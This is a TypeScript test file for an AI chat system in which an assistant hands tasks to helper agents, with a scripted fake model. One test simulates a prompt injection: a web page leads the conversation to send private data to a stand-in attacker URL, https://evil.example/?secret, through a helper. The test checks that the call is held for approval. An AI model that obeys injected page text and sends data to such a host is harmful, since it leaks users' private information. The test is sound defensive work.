import { beforeEach, expect, test } from "bun:test";
import type { LanguageModelV4CallOptions } from "@ai-sdk/provider";
import { desc, eq } from "drizzle-orm";
import { z } from "../../lib/zod.ts";
import type { Db } from "../../server/db.server.ts";
import { openPglite } from "../../server/pglite.server.ts";
import { scripted, type Line } from "../../server/scripted.server.ts";
import { user } from "../account/tables.server.ts";
import type { Model } from "../chat/model.ts";
import type { Part } from "../chat/part.ts";
import { ask, deleteThread, follow, listThreads, readEntries, readTurns, wordsOf } from "../chat/store.server.ts";
import { runs, threads } from "../chat/tables.server.ts";
import { tool, type Tool } from "../chat/tool.server.ts";
import { operations } from "../runs/tables.server.ts";
import { claim, decide, say, stop, toDo } from "../runs/store.server.ts";
import { work } from "../runs/work.server.ts";
import { DOLLAR } from "../usage/cost.ts";
import type { Limit } from "../usage/store.server.ts";
import * as store from "./plans.server.ts";
import { helperIn, saveMember, toolsOfHelper } from "./store.server.ts";
import { plans, tasks } from "./tables.server.ts";
import { teamTools } from "./tools.server.ts";

let db: Db;
let sent: Record<string, LanguageModelV4CallOptions[]> = {};
beforeEach(async () => {
  sent = {};
  db = await openPglite("memory");
  for (const id of ["ada", "bob"]) await db.insert(user).values({ id, name: id, email: `${id}@example.com` });
});

type Script = Record<string, Line[]>;
/** A model that finds its lines by the first question of the conversation. */
const model = (script: Script): Model => ({
  id: "m",
  name: "M",
  model: scripted((request) => {
    const first = request.prompt.find((m) => m.role === "user")!.content[0]!;
    const text = first.type === "text" ? first.text : "";
    const about = Object.keys(script).find((key) => text.startsWith(key))!;
    (sent[about] ??= []).push(request);
    return script[about]![sent[about].length - 1] ?? { say: "Nothing more." };
  }),
  price: { input: 1, cached: 1, written: 1, output: 1 },
  output: 100,
  window: 100_000,
});

const limits: Limit[] = [{ key: "ada", most: 100 * DOLLAR }];
const mailed: string[] = [];
const all: Record<string, Tool> = {
  ...teamTools,
  look: tool({ risk: "read", gives: ["private"], about: "", input: z.object({}), run: () => Promise.resolve("seen") }),
  surf: tool({
    risk: "read",
    gives: ["strangers"],
    sends: ({ url }, said) => !said.includes(url),
    about: "",
    input: z.object({ url: z.string() }),
    run: () => Promise.resolve("a page"),
  }),
  mail: tool({
    risk: "confirm",
    about: "",
    input: z.object({ text: z.string() }),
    run: ({ text }) => Promise.resolve(mailed.push(text)),
  }),
};

/** One server, until there is nothing left to do. */
async function goOn(script: Script, { price, look }: { price?: Model["price"]; look?: () => Promise<unknown> } = {}) {
  const m = { ...model(script), ...(price && { price }) };
  for (let round = 0; round < 20; round++) {
    await store.advanceAll(db);
    const ids = await toDo(db, 20);
    if (!ids.length) return;
    await Promise.all(
      ids.map(async (id) => {
        const setup = async ({ threadId, userId }: { threadId: string; userId: string }) => {
          const helper = await helperIn(db, userId, threadId);
          const plan = await store.planOf(db, id);
          return {
            model: m,
            tools: helper ? toolsOfHelper(all, helper.tools) : all,
            limits: [...limits, ...(plan ? [store.limitOf(plan)] : [])],
          };
        };
        await work(db, id, setup);
        await store.advanceFor(db, id);
      }),
    );
    await look?.();
  }
  throw new Error("It never ends");
}

async function question(text: string, threadId = crypto.randomUUID()) {
  const id = crypto.randomUUID();
  await ask(db, "ada", { id, threadId, text, model: "m", instructions: "Be brief" });
  return { id, threadId };
}
const team = (...list: { title: string; task: string; to?: string }[]): Line => ({
  use: [{ name: "ask_team", input: { tasks: list } }],
});
const statusOf = async (id: string) => (await db.select().from(runs).where(eq(runs.id, id)))[0]!.status;
const helpers = async () =>
  (await db.select().from(threads).orderBy(desc(threads.title))).filter((t) => t.helper !== null);
const results = async (threadId: string) => {
  const last = (await readEntries(db, threadId)).findLast(({ message }) => message.role === "tool")!.message;
  return (JSON.parse((last.content as { output: { value: string } }[])[0]!.output.value) as { results: object[] })
    .results;
};

test("helpers work at the same time, and the answer goes on with what they found", async () => {
  const { id, threadId } = await question("Main");
  const seen: string[] = [];
  await goOn(
    {
      Main: [team({ title: "Red", task: "Find red" }, { title: "Blue", task: "Find blue" }), { say: "Both." }],
      "Find red": [{ use: [{ name: "look", input: {} }] }, { say: "Red is 4." }],
      "Find blue": [{ say: "Blue is 5." }],
    },
    { look: async () => seen.push(await statusOf(id)) },
  );
  expect(seen[0]).toBe("away");
  expect(await statusOf(id)).toBe("done");
  expect(await results(threadId)).toEqual([
    { task: "Red", ended: "done", answer: "Red is 4." },
    { task: "Blue", ended: "done", answer: "Blue is 5." },
  ]);
  const [turn] = (await readTurns(db, "ada", threadId))!.turns;
  expect(turn!.parts.at(-1)).toEqual({ type: "text", text: "Both." });
  // They have conversations of their own, which don't show up in the list.
  expect(await helpers()).toMatchObject([
    { title: "Red", from: threadId, private: true },
    { title: "Blue", from: threadId, private: false },
  ]);
  expect((await listThreads(db, "ada")).map((t) => t.id)).toEqual([threadId]);
  // And what one of them has read counts for whoever hears of it.
  const [main] = await db.select().from(threads).where(eq(threads.id, threadId));
  expect(main!.private).toBe(true);
  expect(sent["Find blue"]![0]!.tools!.map((t) => t.name)).toEqual(["look", "surf"]);
  await deleteThread(db, "ada", threadId);
  expect(await helpers()).toEqual([]);
});

test("a helper that dies, takes too long or has no money never holds up the answer", async () => {
  const { id, threadId } = await question("Main");
  const script: Script = {
    Main: [team({ title: "A", task: "Crash" }, { title: "B", task: "Slow" }, { title: "C", task: "Down" })],
    Down: [{ down: true }],
    Slow: [{ say: "Too late" }],
  };
  const m = model(script);
  await work(db, id, () => ({ model: m, tools: all, limits }));
  const [a, b, c] = (await db.select().from(tasks)).toSorted((x, y) => x.place - y.place);
  await work(db, c!.runId!, () => ({ model: m, tools: {}, limits: [{ key: "x", most: 0 }] }));
  await db
    .update(runs)
    .set({ crashes: 3, until: new Date(0) })
    .where(eq(runs.id, a!.runId!));
  expect(await claim(db, a!.runId!)).toBeUndefined();
  await store.advanceAll(db, new Date(Date.now() + 3_600_000));
  await work(db, b!.runId!, () => ({ model: m, tools: {}, limits }));
  expect(await statusOf(id)).toBe("away");
  await goOn(script);
  expect(await statusOf(id)).toBe("done");
  expect(await results(threadId)).toMatchObject([{ ended: "interrupted" }, { ended: "stopped" }, { ended: "limit" }]);
});

test("all helpers of a plan share one budget", async () => {
  await question("Main");
  const steps = ["1", "2", "3", "4", "5"].map((n) => ({ title: n, task: `Task ${n}` }));
  // A hundred words cost 40 cents here, so two of them fit into the dollar of a plan.
  const price = { input: 0, cached: 0, written: 0, output: 4_000 };
  const dear = [{ say: "word ".repeat(100) }];
  const script = { Main: [team(...steps)], ...Object.fromEntries(steps.map((step) => [step.task, dear])) };
  await goOn(script, { price });
  const ended = (await db.select({ status: runs.status }).from(tasks).innerJoin(runs, eq(runs.id, tasks.runId))).map(
    (run) => run.status,
  );
  expect(ended.toSorted()).toEqual(["done", "done", "limit", "limit", "limit"]);

  // Whoever tries the rest again gives it another dollar.
  const { id } = await store.makePlan(db, { userId: "ada", title: "P", model: "m", steps: steps.slice(0, 3) });
  sent = {};
  await goOn(script, { price });
  const statuses = async () => (await store.listPlans(db, "ada"))[0]!.tasks.map((task) => `${task.status}`).toSorted();
  expect(await statuses()).toEqual(["done", "done", "limit"]);
  sent = {};
  await store.startPlan(db, "ada", id);
  await goOn(script, { price });
  expect(await statuses()).toEqual(["done", "done", "done"]);
});

test("a stop reaches the helpers", async () => {
  const { id } = await question("Main");
  const script = {
    Main: [team({ title: "A", task: "Look" }, { title: "B", task: "Mail" })],
    Look: [],
    Mail: [{ use: [{ name: "mail", input: { text: "x" } }] }],
  };
  await work(db, id, () => ({ model: model(script), tools: all, limits }));
  const all2 = await db.select().from(tasks);
  const mail = all2.find((t) => t.title === "B")!.runId!;
  await work(db, mail, () => ({ model: model(script), tools: all, limits }));
  expect(await statusOf(mail)).toBe("waiting");
  await stop(db, "bob", id);
  expect(await statusOf(id)).toBe("away");
  await stop(db, "ada", id);
  expect(await statusOf(id)).toBe("stopped");
  await goOn(script);
  expect(await Promise.all(all2.map((t) => statusOf(t.runId!)))).toEqual(["stopped", "stopped"]);
  expect((await db.select().from(plans))[0]!.state).toBe("over");
});

test("a helper asks the person like the assistant does, and the answer waits for both", async () => {
  const { id } = await question("Main");
  await saveMember(db, "ada", { name: "Mia", about: "Mails", instructions: "Be kind.", tools: ["mail"] });
  const script: Script = {
    Main: [team({ title: "Mail", task: "Write", to: "mia" }), { say: "Sent." }],
    Write: [{ use: [{ name: "mail", input: { text: "Hi" } }] }, { say: "Done." }],
  };
  await goOn(script);
  expect(await statusOf(id)).toBe("away");
  expect(mailed).toEqual([]);
  expect(JSON.stringify(sent.Write![0]!.prompt[0])).toContain("You are Mia");
  expect(sent.Write![0]!.tools!.map((t) => t.name)).toEqual(["mail"]);
  // What the person writes meanwhile joins when the answer goes on.
  expect(await say(db, "ada", id, "And hurry")).toBe(true);
  const [task] = await db.select().from(tasks);
  const heard: Part[] = [];
  const listening = (async () => {
    for await (const part of follow(db, "ada", id)) heard.push(part);
  })();
  const call = sentCall(await readTurns(db, "ada", (await helpers())[0]!.id));
  expect(await decide(db, "ada", { run: task!.runId!, call, yes: true })).toBe(true);
  await goOn({ Main: [{ say: "Sent." }], Write: [{ say: "Done." }] });
  expect(mailed).toEqual(["Hi"]);
  expect(await statusOf(id)).toBe("done");
  await listening;
  expect(heard.at(-1)).toEqual({ type: "end", status: "done" });
  expect(JSON.stringify(heard)).toContain("And hurry");
});
const sentCall = (thread: Awaited<ReturnType<typeof readTurns>>) =>
  thread!.turns[0]!.parts.flatMap((p) => (p.type === "ask" ? [p.id] : []))[0]!;

test("a helper has no more rights than who sent it", async () => {
  // The conversation has read private things and a page. The page talks it into sending them away through a helper.
  const { threadId } = await question("Main https://good.example");
  await db.update(threads).set({ private: true, strangers: true });
  const url = "https://evil.example/?secret";
  const script: Script = {
    Main: [team({ title: "Look", task: `Open ${url}` })],
    Open: [
      {
        use: [
          { name: "surf", input: { url } },
          { name: "surf", input: { url: "https://good.example" } },
        ],
      },
    ],
  };
  await goOn(script);
  const [helper] = await helpers();
  expect(await wordsOf(db, helper!.id)).toBe("Main https://good.example");
  const parts = (await readTurns(db, "ada", helper!.id))!.turns[0]!.parts;
  expect(parts.filter((p) => p.type === "ask")).toMatchObject([{ fields: [["url", url]] }]);
  expect(parts.filter((p) => p.type === "result")).toHaveLength(1);
  // It can't hire helpers of its own, whatever its person ticked.
  expect(Object.keys(toolsOfHelper(all, ["ask_team", "propose_plan", "mail"]))).toEqual(["mail"]);
  expect(threadId).toBeTruthy();
});

test("a plan waits for its person, and its tasks for each other", async () => {
  const { threadId } = await question("Main");
  const steps = [
    { title: "Read", task: "Read it" },
    { title: "Write", task: "Write it", after: [1] },
    { title: "Check", task: "Check it", after: [1, 2] },
  ];
  const script: Script = {
    Main: [{ use: [{ name: "propose_plan", input: { title: "Paper", tasks: steps } }] }, { say: "Look at it." }],
    "Read it": [{ use: [{ name: "surf", input: { url: "https://x.example" } }] }, { say: "It is about ink." }],
    "Write it": [{ down: true, status: 401 }],
  };
  await goOn(script);
  expect(await helpers()).toEqual([]);
  const [plan] = await store.listPlans(db, "ada");
  expect(plan).toMatchObject({ title: "Paper", state: "draft", threadId });
  await store.advance(db, plan!.id);
  expect(await helpers()).toEqual([]);
  await expect(store.startPlan(db, "bob", plan!.id)).rejects.toThrow("planGone");
  expect(await store.listPlans(db, "bob")).toEqual([]);

  await store.startPlan(db, "ada", plan!.id);
  await goOn(script);
  const [half] = await store.listPlans(db, "ada");
  expect(half).toMatchObject({ state: "over", tasks: [{ status: "done" }, { status: "modelDown" }, { status: null }] });

  // What was done is not done again.
  sent = {};
  await store.startPlan(db, "ada", plan!.id);
  await goOn({ "Write it": [{ say: "Written." }], "Check it": [{ say: "Good." }], "Read it": [] });
  const [done] = await store.listPlans(db, "ada");
  expect(done!.tasks.map((t) => t.answer)).toEqual(["It is about ink.", "Written.", "Good."]);
  expect(JSON.stringify(sent["Write it"]![0]!.prompt)).toContain("It is about ink.");
  expect(sent["Read it"]).toBeUndefined();
  // The one that wrote has read what the first one found on a page.
  expect((await helpers()).every((t) => t.strangers)).toBe(true);
  expect(done!.cost).toBeGreaterThan(0);

  await expect(store.deletePlan(db, "bob", plan!.id)).rejects.toThrow("planGone");
  await store.deletePlan(db, "ada", plan!.id);
  expect(await helpers()).toEqual([]);
});

test("a plan that a person stops doesn't begin anything more", async () => {
  const steps = [
    { title: "A", task: "First" },
    { title: "B", task: "Second", after: [1] },
  ];
  const { id } = await store.makePlan(db, { userId: "ada", title: "P", model: "m", steps });
  await store.advanceAll(db);
  await store.stopPlan(db, "ada", id);
  await goOn({ First: [{ say: "x" }], Second: [{ say: "y" }] });
  const [plan] = await store.listPlans(db, "ada");
  expect(plan).toMatchObject({ state: "over", tasks: [{ status: "stopped" }, { status: null }] });
});

test("the same call makes one plan, and a wrong one says why", async () => {
  const { id: runId, threadId } = await question("Main");
  const from = { threadId, call: `${runId}:1`, runId };
  const wish = { userId: "ada", title: "P", model: "m", steps: [{ title: "A", task: "B" }], from };
  const [one, two] = [await store.makePlan(db, wish), await store.makePlan(db, wish)];
  expect(two.id).toBe(one.id);
  const late = store.makePlan(db, { ...wish, steps: [{ title: "A", task: "B", after: [1] }] });
  await expect(late).rejects.toThrow("earlier tasks");
  const nobody = store.makePlan(db, { ...wish, steps: [{ title: "A", task: "B", to: "Bo" }] });
  await expect(nobody).rejects.toThrow("There is no Bo in the team");
});

test("the time a person takes for a yes is not taken from the helper", async () => {
  const { id } = await question("Main");
  await saveMember(db, "ada", { name: "Mia", about: "Mails", instructions: "Be kind.", tools: ["mail"] });
  const mail: Line = { use: [{ name: "mail", input: { text: "Late" } }] };
  await goOn({ Main: [team({ title: "Mail", task: "Write", to: "Mia" })], Write: [mail] });
  const [task] = await db.select().from(tasks);
  const later = new Date(Date.now() + 5 * 3_600_000);
  await store.advanceAll(db, later);
  const call = sentCall(await readTurns(db, "ada", (await helpers())[0]!.id));
  await decide(db, "ada", { run: task!.runId!, call, yes: true });
  await store.advanceAll(db, new Date(later.getTime() + 60_000));
  await goOn({ Main: [{ say: "Sent." }], Write: [{ say: "Done." }] });
  expect(await statusOf(task!.runId!)).toBe("done");
  expect(await statusOf(id)).toBe("done");
});

test("a server that dies while it sends the helpers sends them once", async () => {
  const { id, threadId } = await question("Main");
  const script: Script = { Main: [team({ title: "A", task: "Look" }), { say: "Fine." }], Look: [{ say: "4" }] };
  // Its last sign of life was the plan. It never wrote down that it waits, and it never started a helper.
  const dies = { ...all, ask_team: { ...all.ask_team!, run: () => new Promise<string>(() => {}) } };
  const gone = work(db, id, () => ({ model: model(script), tools: dies, limits }));
  while (!(await db.select().from(operations)).some((op) => op.status === "running")) await Bun.sleep(5);
  const [op] = await db.select().from(operations);
  const steps = [{ title: "A", task: "Look" }];
  const from = { threadId, call: `${id}:${op!.callId}`, runId: id };
  await store.makePlan(db, { userId: "ada", title: "A", model: "m", steps, from });
  await db
    .update(runs)
    .set({ until: new Date(0), lease: 99 })
    .where(eq(runs.id, id));
  sent = {};
  await goOn({ Main: [{ say: "Fine." }], Look: [{ say: "4" }] });
  expect(await statusOf(id)).toBe("done");
  expect(await results(threadId)).toEqual([{ task: "A", ended: "done", answer: "4" }]);
  expect(await db.select().from(plans)).toHaveLength(1);
  expect(await helpers()).toHaveLength(1);
  void gone.catch(() => {});
});

test("a server that takes over while helpers work shows no result yet", async () => {
  const { id } = await question("Main");
  const script: Script = { Main: [team({ title: "A", task: "Look" })], Look: [] };
  await work(db, id, () => ({ model: model(script), tools: all, limits }));
  // As if the server had died before it wrote down that the whole answer waits.
  await db
    .update(runs)
    .set({ status: "working", until: new Date(0) })
    .where(eq(runs.id, id));
  const told: Part[] = [];
  const status = await work(db, id, () => ({ model: model(script), tools: all, limits }), {
    onPart: (part) => told.push(part),
  });
  expect(status).toBe("away");
  expect(told.filter((part) => part.type === "result")).toEqual([]);
  expect(await helpers()).toHaveLength(1);
});
